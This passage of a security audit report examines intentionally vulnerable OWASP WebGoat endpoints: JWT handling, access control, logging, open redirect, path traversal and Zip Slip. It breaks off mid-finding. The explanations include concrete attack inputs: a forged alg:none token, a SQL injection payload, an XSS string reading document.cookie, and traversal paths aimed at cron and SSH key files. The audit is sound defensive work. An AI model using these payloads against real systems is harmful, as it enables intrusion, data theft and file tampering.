- **Explanation**: The endpoint `/IDOR/profile/{userId}` takes a fully attacker-controlled path variable and uses it to construct a `UserProfile`, whose data (`requestedProfile.profileToMap()`) is returned in the response. The only authorization performed is that the session attribute `idor-authenticated-as` equals `"tom"`; there is no check that the authenticated user is authorized to view the requested profile — the code comment itself admits the missing horizontal access control check. An attacker with a session authenticated as `tom` (or who can set the session values) simply issues `GET /IDOR/profile/2342388` and receives another user's profile data, achieving horizontal privilege escalation and unauthorized disclosure of that user's information. (This is the intentionally vulnerable lesson endpoint of OWASP WebGoat, but as written it is a concrete broken-access-control weakness: any real deployment of this pattern would leak other users' data.)

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] JWT signature verification bypass via `alg: none`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
  if ("none".equals(jwt.getHeader().get("alg"))) {
    return ok(success(this).feedback("jwt-refresh-alg-none").build());
  }
```
- **Explanation**: With jjwt 0.9.x, `Jwts.parser().setSigningKey(...).parse(...)` only verifies the signature when the `alg` header is not `none`; configuring a signing key does not reject unsigned tokens. An attacker crafts a token such as `eyJhbGciOiJub25lIiwidHlwIjoiSldTIn0.eyJ1c2VyIjoiVG9tIn0.` (header `{"alg":"none"}`, payload `{"user":"Tom"}`, empty signature) and posts it to `/JWT/refresh/checkout`: the forged claims are fully trusted, producing an authentication bypass. The same forged token sent to `/JWT/refresh/newToken` (lines 120–122) together with any valid refresh token makes the server mint a legitimately signed access/refresh token pair for an attacker-chosen user, escalating the bypass into persistent privilege escalation.

### [HIGH] Hardcoded credentials and JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The account password used at `/JWT/refresh/login` and the HS512 signing secret are compiled into the source. Anyone with access to the repository, or who decompiles the deployed Spring Boot JAR, can authenticate as Jerry and, more importantly, forge arbitrary validly-signed JWTs (e.g., claims `{"user":"Tom","admin":"true"}`) that are accepted by both `/JWT/refresh/checkout` and `/JWT/refresh/newToken`. This completely defeats token-based authentication and cannot be remediated without rebuilding/redeploying the application, since the secret cannot be rotated independently (CWE-321).

### [MEDIUM] Access tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69`
- **CWE**: CWE-613
- **Evidence**:
```java
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The access token is issued without any `exp` claim (only an `iat` set 10 days in the future), so jjwt will never reject it as expired. A stolen access token remains valid indefinitely, and a stolen refresh token stays valid until used, since entries in `validRefreshTokens` never expire or get purged. This makes token theft (e.g., via logs, proxies, XSS) a permanent compromise instead of a bounded one.

### [MEDIUM] Refresh tokens generated with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-338
- **Evidence**:
```java
String refreshToken = RandomStringUtils.randomAlphabetic(20);
validRefreshTokens.add(refreshToken);
```
- **Explanation**: `RandomStringUtils` is backed by `java.util.Random`, a 48-bit linear congruential generator that is explicitly documented as unsuitable for security-sensitive purposes. Refresh tokens are bearer credentials that can be redeemed at `/JWT/refresh/newToken` for new access/refresh token pairs. An attacker who observes their own issued token (obtainable by logging in) can recover the generator's internal state from the output and predict refresh tokens subsequently issued to other users, then redeem them to mint tokens for arbitrary claimed identities. A CSPRNG (`SecureRandom`) must be used for token generation.

### [LOW] Check-then-act race allows single-use refresh token replay
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-367
- **Evidence**:
```java
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The single-use enforcement is a non-atomic `contains`/`remove` on a shared, non-thread-safe `ArrayList`. Two concurrent requests presenting the same refresh token can both pass the `contains` check before either `remove` executes, so both receive new token pairs. This defeats the one-time-use revocation property of refresh tokens, allowing replay of a token that should already have been invalidated (and risking corruption of the shared list under concurrent access).

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded dictionary-word JWT signing key enables token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 key used to sign and verify JWTs (lines 55 and 63) is one of only five hardcoded dictionary words, base64-encoded. An attacker fetches a legitimate token from `/JWT/secret/gettoken`, then performs an offline dictionary/brute-force attack against the HMAC (the candidate space is at most 5 known words, and trivially covered by any common-password wordlist). Once the secret is recovered, the attacker can forge a token carrying `username: "WebGoat"`, which is all the `login` check at line 70 (`WEBGOAT_USER.equalsIgnoreCase(user)`) requires — a complete authentication bypass for this endpoint (the same key is the sole trust anchor for both token issuance and validation). In a real deployment, a recoverable JWT signing key allows impersonation of arbitrary users. This is also a CWE-798 (hard-coded credentials) weakness.

### [LOW] Secret selection uses non-cryptographic `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330
- **Evidence**:
```
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: A security-relevant value (which signing key protects the JWTs) is chosen with a predictable, non-cryptographic PRNG. Since `Random` is seeded predictably and the pool has only 5 entries, the effective entropy of the secret is at most ~2.3 bits; an attacker who can observe several issued tokens may even correlate outputs to infer the PRNG state. `SecureRandom` should be used for any security decision, though the underlying hardcoded pool must be removed regardless.

### [LOW] Internal exception messages reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209
- **Evidence**:
```
      return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: Raw exception messages from the JWT parser (e.g., signature-mismatch, unsupported algorithm, or malformed-claim errors from the jjwt library) are returned verbatim in the response output. This gives attackers an error oracle that reveals exactly why a forged token was rejected (bad signature vs. wrong claims vs. wrong algorithm), materially assisting offline key-cracking and token-crafting attempts, and may disclose internal library/class details. Error responses should return a generic message and log the detailed exception server-side.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] JWT signature verification bypass — unsigned `alg:none` tokens accepted
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
```
- **Explanation**: The parser uses jjwt's `parse()` instead of `parseClaimsJws()`. `parse()` only verifies a signature if one is present; it does **not** reject unsigned (`alg: none`) tokens even though a signing key is configured. The same flawed parsing is used in `vote()` (line 177) and the admin-only `resetVotes()` (line 200). An attacker takes any token, changes the header to `{"alg":"none"}`, sets `"admin":"true"` in the payload, drops the signature segment, and sends it as the `access_token` cookie to `POST /JWT/votings`. The claims are trusted without any signature check, `isAdmin` evaluates to true, and the votes are reset — a complete authentication/authorization bypass requiring no secret knowledge. The same forged token also passes the `validUsers.contains(user)` check in `getVotes`/`vote`, allowing voting as any valid user.

### [HIGH] Hardcoded low-entropy JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC-SHA512 secret that guards all three endpoints is a hardcoded, dictionary-grade password ("victory") that is merely Base64-obfuscated and compiled into the application. Anyone with access to the source or the deployed JAR can read it, and even without source access it can be recovered in seconds by offline brute-forcing the HMAC of any captured token. With the key, an attacker can mint arbitrary valid tokens — including `"admin":"true"` or any `"user"` value — gaining admin privileges over the voting endpoints and impersonating any valid user.

### [LOW] JWT never expires — `iat` set to future date instead of `exp`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The code sets the issued-at timestamp 10 days in the future (apparently intended as an expiry) and never sets the `exp` claim. Tokens issued by `/JWT/votings/login` therefore never expire and there is no server-side revocation, so a stolen token grants access to the voting endpoints indefinitely.

### [LOW] Session token cookie set without HttpOnly, Secure or SameSite attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The bearer token that authenticates the state-changing `vote` and `resetVotes` operations is stored in a cookie without `HttpOnly`, `Secure`, or `SameSite` flags. Any XSS on the application can exfiltrate the token via `document.cookie` (and, combined with the missing expiration above, use it forever), and the token is also transmitted over plain HTTP since `Secure` is not enforced.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via attacker-controlled JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:70-76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken verbatim from the JWT header and concatenated into a SQL statement. Because key resolution happens *before* signature verification, an attacker can send a completely unsigned/forged token whose header contains SQL injection payload in `kid` — the query is executed regardless of token validity. By injecting e.g. `x' UNION SELECT '<base64 of a secret the attacker knows>'--`, the resolver returns an attacker-chosen HMAC key, letting the attacker sign a token with `username: Tom` that passes `parseClaimsJws` (line 86) and the `Tom` check (line 95), i.e., full signature-verification bypass and user impersonation. The injection also permits UNION/error-based extraction of the real signing keys stored in `jwt_keys` and arbitrary reads of other database data.

### [LOW] Raw SQL exception message returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:80-88`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  errorMessage[0] = e.getMessage();
}
return null;
}
...
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw `SQLException` message is reflected back in the HTTP response. Database error messages expose SQL fragments, table/column names and driver details, which directly facilitates exploitation of the SQL injection above (e.g., error-based injection to confirm payloads and enumerate the `jwt_keys` table without blind techniques).

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Admin password written to application logs (log bleeding)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```java
public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
}
```
- **Explanation**: The constructor generates the admin password and writes it to the application log at INFO level, protected only by Base64 encoding — a bidirectional encoding, not hashing or encryption, decodable by anyone with a single `base64 -d`. Any party with read access to the log output (operators with excessive access, shipped/aggregated log archives, CI logs, or an attacker who obtains any log-read or log-injection primitive elsewhere in the application) can recover the full admin credential. The password is then replayed to `/LogSpoofing/log-bleeding` with `username=Admin` (line 43) to pass the privileged check, since the comparison at line 43 accepts exactly this logged value. Credentials must never be logged, even encoded; this is the classic "log bleeding" credential-leak weakness the endpoint is meant to guard against, and the log statement completely undermines the secret's confidentiality.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via blacklist-only filtering of user-controlled output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The raw, attacker-controlled `username` parameter is rewritten into HTML (`\n` → `<br/>`) and reflected verbatim in the `AttackResult.output`, which the client renders as HTML (this is exactly why the code bothers to convert newlines to `<br/>` and to blacklist `<p>`/`<div>`). The filter is a trivial tag blacklist: any other markup — including elements with JavaScript event handlers such as `<img src=x onerror=...>` or `<svg onload=...>` — passes untouched. A payload like `<img src=x onerror=alert(document.cookie)><br/>admin` also satisfies the success condition at line 31 (`<br/>` appears before `admin`) and is echoed back to the client, where the injected event handler executes in the victim's authenticated session. Because the endpoint reads plain POST parameters, an attacker can deliver the payload by luring a victim to a page that auto-submits a form to `/LogSpoofing/log-spoofing`, resulting in script execution in the victim's browser (session/cookie theft, actions on behalf of the user). Proper output encoding (HTML-escape the value and let the client render it as text, or use an allowlist) is required; blacklisting individual tags is not a defense.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hashed with fast SHA-256 and a static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```java
  protected String genUserHash(String username, String password, String passwordSalt)
      throws Exception {
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
  }
```
- **Explanation**: The class derives a hash directly from the user's real password using a single, unsalted-iteration SHA-256 digest with a static, short, predictable salt (acknowledged in the code comment). This hash is stored in a display object exposed via `@Getter` for admins to view user attributes, so it is intended to be rendered in API responses. Because SHA-256 is a fast general-purpose hash (not a password-hashing scheme) and the salt does not vary per user, anyone who obtains a displayed hash — e.g., by exploiting the missing access control this lesson area deals with, or any admin-data leak — can perform high-speed offline dictionary/brute-force attacks to recover the original passwords, leading to account takeover (including of admin accounts whose hashes are shown). The fix is to use an adaptive, per-user-salted password hashing function (Argon2, bcrypt, scrypt, or PBKDF2) and never expose password-derived values in display objects.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hard-coded, predictable password salts
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-760
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: Password-hashing salts are hard-coded as compile-time constants in the source. Because the salt is static and predictable (and the source is publicly available), every password hashed with these values shares the same known salt, which allows an attacker to precompute hash dictionaries/rainbow tables and perform offline cracking far more efficiently if the hashed credentials are ever exposed (e.g., leaked user file or database dump). Proper practice is a unique, randomly generated salt per password, ideally handled transparently by a password-hashing scheme such as bcrypt, scrypt, or Argon2. Note that in this specific project (OWASP WebGoat) the values are intentionally insecure for training purposes and protect only fictional lesson accounts, which is why the severity is rated LOW rather than higher.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level authorization on user listing endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {

  ModelAndView model = new ModelAndView();
  model.setViewName("list_users");
  List<User> allUsers = userRepository.findAllUsers();
```
```
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both listing endpoints return the entire user table (including administrator accounts) to any caller, with no role or ownership check — in contrast to `usersFixed()` (lines 65–74), which explicitly verifies `currentUser.isAdmin()` before returning data. Any authenticated user (or any anonymous caller if the route is not behind authentication) can enumerate all accounts via `GET /access-control/users`, including account names and password-derived material (see the `DisplayUser` construction), enabling reconnaissance and feeding the offline password-cracking weakness below.

### [CRITICAL] Unauthenticated user creation with mass assignment of the admin flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The handler performs no authorization check whatsoever — any caller can persist an arbitrary account. Additionally, the request body is bound directly to the `User` entity, which carries an `admin` property (proven by `currentUser.isAdmin()` at line 67), so an attacker can submit a body such as `{"username":"attacker","password":"pass","admin":true}` and have the account stored with administrator privileges — a direct privilege escalation (mass assignment, CWE-915). The same handler also serves `access-control/users-admin-fix`, whose GET counterpart enforces the admin check (lines 66–73), so the endpoint designated as "admin" accepts writes from any non-admin user. Impact: full administrative access to the application's user management.

### [MEDIUM] Password hash material exposed using a hardcoded static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-760
- **Evidence**:
```
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
```
              .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
```
- **Explanation**: The display objects returned to clients are constructed from the full `User` entity together with the compile-time constant `PASSWORD_SALT_SIMPLE` (imported from `MissingFunctionAC`, lines 7–8), i.e., the API hands out per-user password hash values computed with a single hardcoded, publicly readable salt. Any user who can reach the listing endpoints (see the broken access control above) obtains every user's hash and can crack weak passwords offline; because the salt is static and identical for all users, precomputed dictionary/rainbow-table attacks are trivial. Passwords must be hashed with a per-user random salt using a slow KDF (bcrypt/Argon2) and never returned to clients.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation (no allowlist of trusted hosts, no scheme check). Spring's `RedirectView` forwards absolute URLs verbatim, so an attacker can craft a link such as `https://<trusted-app>/OpenRedirect/realRedirect?url=https://evil.example/phish` (or `url=//evil.example`, or `url=https://evil.example%2f..`) that makes the trusted application issue a genuine 302 redirect to an attacker-controlled site. Because the link the victim clicks points at the legitimate domain, this is exploitable for phishing (e.g., redirecting to a spoofed login page), malware delivery, and bypassing URL/anti-phishing filters that only inspect the initial domain. The code comment notes the flaw is intentional (training exercise), but in a running deployment it is a real, unauthenticated, trivially exploitable open redirect; impact is confined to redirection, hence MEDIUM.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path traversal in file upload via attacker-controlled `fullName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is fully attacker-controlled and is passed to `ProfileUploadBase.execute()` without any validation, canonicalization, or filename stripping. The base class uses it to construct the destination path of the uploaded file beneath `webgoat.server.directory/PathTraversal/<username>`, so an attacker can supply traversal sequences (e.g. `fullName=../../../../tmp/evil.jsp` or `..\..\..\evil.bat`) together with an arbitrary file body to write files anywhere the server process has write permission. Overwriting cron entries, startup scripts, or web-content/configuration files turns this arbitrary file write into remote code execution. The endpoint accepts any content type (`consumes = ALL_VALUE`) and requires only an authenticated session, so any user can exploit it by POSTing a multipart request to `/PathTraversal/profile-upload` with a crafted `fullName` value.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [CRITICAL] Arbitrary file write via path traversal in uploaded file name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is attacker-controlled and is never sanitized or validated against `uploadDirectory`. `new File(uploadDirectory, fullName)` resolves `../` sequences (and absolute paths on some platforms), so a request with `fullName=../../../../tmp/evil.jsp` (or `..\\..\\evil.jsp` on Windows) causes the multipart file's bytes — fully attacker-controlled content — to be written to any location writable by the server process. The `attemptWasMade(...)` check at line 55 runs only *after* the file has already been written, so it detects the traversal but does not prevent it. An attacker can create or overwrite arbitrary files (e.g., `~/.ssh/authorized_keys`, cron jobs, application configuration files, scripts in web-served directories), resulting in information tampering and typically remote code execution.

### [LOW] Extension allowlist bypassed when serving profile picture
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:108-112`
- **CWE**: CWE-184
- **Evidence**:
```
.filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
.findFirst()
.map(
    file -> {
      try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters directory entries to `jpg`/`png`, but the file actually opened is `profileDirectoryFiles[0]` — the first entry of the *unfiltered* directory listing — instead of the filtered lambda parameter `file`. Any file placed in the user's upload directory (e.g., uploaded via the upload endpoint with a non-image name such as `evil.html`) is read and returned to the client base64-encoded under an `image/jpeg` content type, defeating the intended extension allowlist. Impact is limited because content is served back within the same user's directory, but the security control is non-functional, so any defense relying on it is void.

### [LOW] Internal exception message (including filesystem paths) returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:63-64`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (IOException e) {
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `IOException` message is placed into the attack-result output that is shown to the user. Java I/O exception messages contain full server-side filesystem paths (e.g., `java.io.FileNotFoundException: /home/webgoat/.webgoat/PathTraversal/... (Permission denied)`), disclosing the server's directory structure and the location of the WebGoat home directory. This information helps an attacker craft targeted path-traversal payloads and map the server filesystem.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Bypassable blacklist sanitization allows path traversal in uploaded file name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-23
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal via the user-controlled `fullName` parameter (used as the target file name by the upload logic in the base class) is a single, non-repeating removal of the literal `../` sequence. This blacklist is trivially bypassable: a payload such as `....//....//....//tmp/evil` collapses back into `../../..//tmp/evil` after one pass of `replace("../", "")`, and `..\` separators work on Windows. There is no canonicalization (e.g., `Paths.normalize()`), no allowlist of file-name characters, and no check that the resolved path remains inside the intended per-user upload directory. An authenticated attacker can therefore write or overwrite files outside the upload directory, which can lead to arbitrary file overwrites (e.g., application or system files) and potentially remote code execution, depending on where the WebGoat home directory points and what is served or executed from it.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal / arbitrary file read via URL-encoded input in profile picture endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The traversal filter is a blacklist applied to the *raw* query string (`getQueryString()`), while the file path is built from the *decoded* parameter (`request.getParameter("id")`). An attacker bypasses the filter with percent-encoding: `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`. The raw query string contains neither `..` nor `/`, but after decoding `id` becomes `../../path-traversal-secret`, and `new File(catPicturesDirectory, id + ".jpg")` resolves outside the intended `cats` directory (to the parent of `PathTraversal`, where the secret file is written). Because the guard on line 103 checks only `catPicture.getName()` (the last path component), it does not stop the traversal, and the file contents are returned to the attacker. The same bypass in the `catPicture.exists()` branch (lines 108-113) returns the base64-encoded contents of any existing file whose name ends in `.jpg` anywhere on the filesystem reachable by the server process. Impact: unauthorized disclosure of server-side files and, in this application, bypass of the lesson's access control to retrieve the secret.

### [MEDIUM] Remote directory listing disclosure via traversal in the not-found branch
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-548
- **Evidence**:
```java
    return ResponseEntity.status(HttpStatus.NOT_FOUND)
        .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
        .body(
            StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                .getBytes());
```
- **Explanation**: When the requested (traversed) file does not exist, the endpoint responds with a comma-delimited listing of `catPicture.getParentFile()`, i.e., an attacker-controlled directory. Combined with the same URL-encoding bypass of the `..`/`/` blacklist (e.g., `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2f%2e%2e%2fnonexistent`), an attacker can enumerate the contents of arbitrary directories on the server (application configuration directories, user homes, etc.). This leaks filesystem structure and file names that are not otherwise readable through the `.jpg`-restricted file-read path, facilitating further targeted attacks.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

Note: this file is part of the WebGoat training app and is intentionally vulnerable; the findings below are real, exploitable weaknesses in the code as written.

### [HIGH] Zip Slip – path traversal during archive extraction allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: The zip entry name (`e.getName()`) is fully attacker-controlled and is used unvalidated to build the extraction target path. `new File(parent, child)` does not canonicalize or verify that the result stays inside `tmpZipDirectory`. An authenticated user can upload a crafted ZIP containing entries such as `../../../../../../etc/cron.d/pwn`, `../../../.ssh/authorized_keys`, or on Windows `..\\..\\AppData\\Roaming\\...`, and `Files.copy(..., REPLACE_EXISTING)` will write the entry contents to any path the WebGoat process can access. This is a classic Zip Slip: arbitrary file write with the privileges of the application, which commonly escalates to remote code execution (overwriting cron jobs, startup scripts, configuration files, or other users' profile pictures). The only check performed on the upload is the `.zip` extension of the outer file (line 58), which does nothing to constrain entry names.

### [MEDIUM] Path traversal in storage location of the uploaded file via client-controlled original filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is supplied by the client and, per the Servlet/Spring documentation, may contain path information. `Path.resolve()` passes `../` sequences through unchanged and, if the filename is absolute (e.g. `/tmp/evil`), returns the absolute path as-is. By sending a multipart request with `filename=../../target/file` (e.g. via curl `;filename=...`), an attacker makes the server write the uploaded bytes (fully attacker-controlled content) outside the temporary directory, achieving an arbitrary file write independent of the ZIP entry traversal. The filename should be reduced to its basename (or a server-generated name) before use.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable `spoof_auth` cookie (no integrity checking)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-565
- **Evidence**:
```
